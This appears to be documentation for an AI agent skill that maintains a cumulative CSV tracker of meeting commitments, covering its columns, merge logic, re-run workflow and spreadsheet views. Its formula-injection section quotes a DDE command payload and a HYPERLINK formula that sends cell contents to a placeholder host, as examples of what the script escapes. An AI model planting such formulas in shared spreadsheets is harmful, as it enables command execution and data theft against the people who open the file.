# The commitments tracker

One CSV that accumulates across every meeting. Not a new file each time. The
point of the tracker is that in March you can answer "what did we agree in
November and did it happen", and no per-meeting file can answer that.

Ask the user once where they want it, then pass that same `--tracker` path on
every run without asking again. Anywhere durable and backed up will do -
`~/commitments-tracker.csv` is a working default and their notes folder is often
the better answer.

**Do not leave `--tracker` off.** The default is `commitments-tracker.csv`
inside the output directory, and since there is one output directory per
meeting, that produces exactly the folder of per-meeting files this file opens
by saying is useless.

## Columns, in this exact order

| Column | Written by | Notes |
|---|---|---|
| `row_key` | script | 16 hex characters. A hash of meeting date, commitment text and quote. Deliberately **not** owner or due date. This is the identity of the commitment. **Never edit or delete this cell** |
| `meeting_date` | script | `YYYY-MM-DD` |
| `meeting_title` | script | |
| `commitment` | script | |
| `owner` | script | A person's name, a role, or `[NO OWNER NAMED]`. A placeholder - `someone`, `TBD` - is rejected before anything is written |
| `due_date` | script | `YYYY-MM-DD`, or `[NO DATE AGREED]`. A spoken period given instead of a date (`timeframe`, "end of Q3") deliberately does **not** appear here: this column stays sortable and unambiguous, and the period is in the follow-up and the decisions record |
| `status` | **you** | Written as `open` when the row is created. Change it by hand to `done`, `dropped`, `superseded`, whatever you use. The script never writes over it, on any run |
| `quote` | script | The sentence behind the commitment. Non-empty by construction |
| `speaker` | script | Who said it, or `[NOT STATED]` |
| `flags` | script | Pipe-separated: `NO-OWNER`, `ROLE-OWNER`, `NO-DATE`, `IMPLIED`. `ROLE-OWNER` means the owner cell holds a role rather than a person - "Support lead", "the design team" - so nobody has actually accepted the item |
| `added_on` | script | The date the row was appended |

The header must match this list exactly. If it does not, the script exits 1,
prints both column lists, and **writes nothing**. It will not silently reshape
a file you have been maintaining. Two things cause this: pointing `--tracker` at
the wrong CSV, and a spreadsheet that reordered or renamed columns on export.
Re-export with the columns in this order, or start a fresh tracker.

## How the merge works

The script reads the whole file, matches on `row_key`, and writes it back
through a temporary file and an atomic rename, so a failure part-way through
cannot truncate a tracker with years of history in it. Every run reports
`+N new, M updated, K unchanged`.

- **Running the same meeting twice changes nothing.** `+0 new, 0 updated,
  4 unchanged`.
- **Filling in a missing owner or date updates the existing row in place.**
  This is the whole point of the key. The skill tells you to ask the room and
  re-run; keying on owner and due date meant that loop did not work. Filling in
  the date used to leave `[NO DATE AGREED]` in the tracker forever while
  reporting `+0 new, 4 already present` as if it had succeeded, and filling in
  the owner used to add a second open row for the same commitment. Now the
  owner, the due date and the flags are refreshed on the matched row and
  nothing is duplicated.
- **Your hand edits to `status` survive every run**, including one that updates
  the owner or the date on the same row.
- **Re-run into the same output directory, with `--overwrite`.** The tracker
  merge is only half the loop; the follow-up and the decisions record have to be
  rewritten too, or the note on disk still says no date was agreed while the
  tracker says 4 September. Writing the corrected run to a fresh directory
  instead leaves two follow-ups for one meeting with nothing marking which is
  current, and the stale one is the one someone forwards. If you do take the
  fresh-directory route, delete the superseded directory.
- **Correcting a typo in the commitment text or the quote adds a new row**,
  because the text is the identity. The old row stays. Delete it by hand if you
  want it gone; the script never deletes anything.
- Two different meetings that produced word-for-word identical commitments on
  the same day collapse to one row. This is rare and intentional; it is the
  same commitment.

## Formula injection

A transcript is untrusted input: it can arrive from a vendor's recording bot, a
shared meeting export, or a counterparty. Any value in `meeting_title`,
`commitment`, `owner`, `due_date`, `quote` or `speaker` that begins with `=`,
`+`, `-`, `@`, a tab or a carriage return is written with a leading apostrophe,
which spreadsheets read as "this is text". The words are unchanged. Without it,
`=cmd|' /C calc'!A0` is a live DDE payload in older Excel and
`=HYPERLINK("http://...&A1")` exfiltrates the adjacent cell on click in current
Excel and Sheets - in a file this skill tells you to open in a spreadsheet and
share.

## Opening it in a spreadsheet

The file is UTF-8 CSV. Excel on Windows may need Data, From Text/CSV, UTF-8
rather than a double-click, or accented names come through mangled. A BOM-marked
file from a previous save is read correctly on the way back in.

Do not let a spreadsheet reformat `due_date`. If it turns `2026-08-11` into
`11/08/2026` on save, the next append still works - rows are matched on `row_key`
alone - but the column stops being sortable and stops being unambiguous, and
re-running that meeting rewrites the cell back to `2026-08-11` and reports it as
an update, because `due_date` is one of the seven columns the script refreshes on
a matched row.

## Useful views once it has some history

- Filter `flags` contains `NO-OWNER`: everything the group agreed and nobody
  picked up. This list is usually the most valuable thing in the file.
- Filter `flags` contains `ROLE-OWNER`: everything assigned to a job title or a
  team rather than a person. A role cannot be chased and cannot reply, so these
  age the same way unowned items do while looking assigned.
- Filter `due_date` = `[NO DATE AGREED]` and `status` = `open`: things that are
  quietly never happening.
- Sort by `owner`, then `due_date`: one person's actual load, with the quote
  next to each item so it can be checked rather than argued about.
- Filter `status` = `open` and `due_date` in the past: the overdue list, with
  evidence attached.
